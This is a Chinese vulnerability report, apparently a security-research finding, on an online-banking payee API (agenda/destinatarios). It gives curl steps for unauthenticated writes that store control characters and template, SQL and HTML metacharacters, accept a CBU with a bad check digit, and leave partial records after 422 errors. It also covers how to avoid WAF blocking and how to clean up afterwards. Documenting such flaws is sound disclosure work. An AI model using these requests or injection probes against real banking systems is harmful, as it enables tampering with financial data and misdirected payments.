# OBE 企业网银 agenda /destinatarios 输入校验缺失（匿名写面）

> 访问控制问题（零鉴权增删改、固定匿名主体）已由同族条目单独记录；本条只记录**内容校验**与**失败半落库**。

## 一、入口与前置

- 读：`GET /obe/modulos/agenda/api/v1.0/agenda`
- 写：`POST /obe/modulos/agenda/api/v1.0/destinatarios`（JSON）
- 删：`DELETE /obe/modulos/agenda/api/v1.0/destinatarios?cuil=<numeroDocumento>`
- 前置：零 Cookie、零 Authorization、仅普通 Chrome UA；服务端固定匿名主体 `idPersona=18833305`（不可通过 `X-Id-Persona` 头、body `idPersona`、body `cuit` 定向）。
- 执行机挂代理时必须 `--noproxy '*'` / `trust_env=False`；限速 ≥3.3s。
- 所有写入值必须是合成值；每次写后 `DELETE ?cuil=<numeroDocumento>` 并回读核对 sha256。

## 二、基线快照

```bash
BASE='https://<OBE_HOST>'
curl -sS --noproxy '*' -A '<Chrome UA>' \
  "$BASE/obe/modulos/agenda/api/v1.0/agenda" -o pre.json
sha256sum pre.json   # 记下 sha256，用于清理核对
```

## 三、复现步骤与判据

### 1) 内容零过滤：长字符串 / 控制字符 / 模板与 SQL 元字符

```bash
post() { curl -sS --noproxy '*' -A '<Chrome UA>' \
  -H 'Content-Type: application/json' -d "$1" \
  "$BASE/obe/modulos/agenda/api/v1.0/destinatarios"; }

# a) 长内容（211 字符）
post '{"nombre":"ZZLONG-AAAAAAAA...-END","numeroDocumento":"<合成DNI>","cbuCvu":"0070999888000098765433","alias":"zzq.synth","nombreBanco":"<BANK>","tipoCuenta":"CA","correo":"zzq@example.com","descripcion":"ZZ-SYNTH","moneda":2}'
# → 200 / 41B {"message":"Se agendó el destinatario."}

# b) 换行/控制字符
post '{"nombre":"ZZNL-TOP\nBOTTOM\tTAB\rCR\u0007BEL", ...}'
# → 200，回读 nombre_titular 逐字含全部控制字符

# c) 模板 / SQL / HTML 元字符
post '{"nombre":"ZZMET-'"'"'-{{7*7}}-${7*7}-\"<>;&|`", ...}'
# → 200，回读逐字原样
```

回读：

```bash
curl -sS --noproxy '*' -A '<Chrome UA>' \
  "$BASE/obe/modulos/agenda/api/v1.0/agenda"
```

判据：`nombre_titular` 与提交值逐字符一致（211 字符可存；上限在 211~220 之间，220 起返回 422「BusinessException: Error al Registrar contacto.」）。`alias` 中的特殊字符同样原样存储。

### 2) CBU 只校验格式，不校验校验位

```bash
# 22 位数字、末位改坏（校验位错误）
post '{"nombre":"ZZ-BADCHK","numeroDocumento":"<合成DNI>","cbuCvu":"0070999888000098765433", ...}'
# → 200 / 41B「Se agendó el destinatario.」，回读 cuentas[].cbu_cvu 原样存储
```

判据：坏校验位 CBU 被接受即证明服务端只做字符/长度格式校验。该缺陷会让明显错误的收款账号进入收款人列表，构成资金误转风险。

### 3) 422 失败仍部分落库（数据完整性缺陷）

```bash
post '{"nombre":"ZZ-PARTIAL-WRITE","numeroDocumento":"<合成DNI>","cbuCvu":"ABCDEF", ...}'
# → 422 {"codigo":"10002","detalle":"...BusinessException: Error al Agendar cuenta."}
```

随后 `GET /agenda`：仍出现 `nombre_titular="ZZ-PARTIAL-WRITE"`、`cuentas=[]` 的联系人（联系人头记录已建、账户子记录未建）。两次复现一致。

判据：请求返回失败但数据库已写入半条记录 → 存在部分提交/事务边界缺陷，可用于污染收款人列表、干扰用户判断。

### 4) 写入主体不可定向（负控）

分别使用 `X-Id-Persona: <其它id>`、body `idPersona`、body `cuit` 等 5 种变体提交，全部 200/41B，新增条目的 `id_persona` 均为固定匿名主体 `18833305`。即该写面不能用于定向污染他人 agenda。

### 5) 清理

```bash
curl -sS --noproxy '*' -X DELETE -A '<Chrome UA>' \
  "$BASE/obe/modulos/agenda/api/v1.0/destinatarios?cuil=<合成DNI>"
# 200 {"message":"Contacto eliminado"}
# 全部清理后 GET /agenda 的 sha256 应与 pre.json 逐字节一致
```

## 四、失败时的常见原因

- **假 200 / 假 422**：走了代理/fake-ip。必须直连；本接口成功响应是 41B JSON。
- **拿到约 9819B 的 HTML（title「Solicitud Rechazada」）**：被前置 F5 BIG-IP ASM 拦截，不是源站响应；降低频率、使用普通浏览器 UA 后重试。
- **422 且 codigo=10002**：可能是业务校验（字段缺失/长度超限/CBU 格式）——注意区分「校验失败」与「部分落库」，必须以随后的 GET 回读为准。
- **DELETE 后仍有残留**：部分失败请求可能只建了联系人头，删除仍需用 `?cuil=<numeroDocumento>`，删除后必须回读 sha256 核对。
- **长度 220 起 422**：`nombre` 上限在 211~220 之间，不要误判为接口不可写。

## 五、影响

- `nombre`/`alias` 中的控制字符与模板/HTML/SQL 元字符原样入库并在 GET 回显，构成下游消费端（转账确认页、通知短信、报表导出）展示层注入的前提条件。
- 坏校验位 CBU 可被录入收款人列表，存在资金误转风险。
- 422 失败仍部分落库产生脏记录，影响用户体验与后续对账/清理。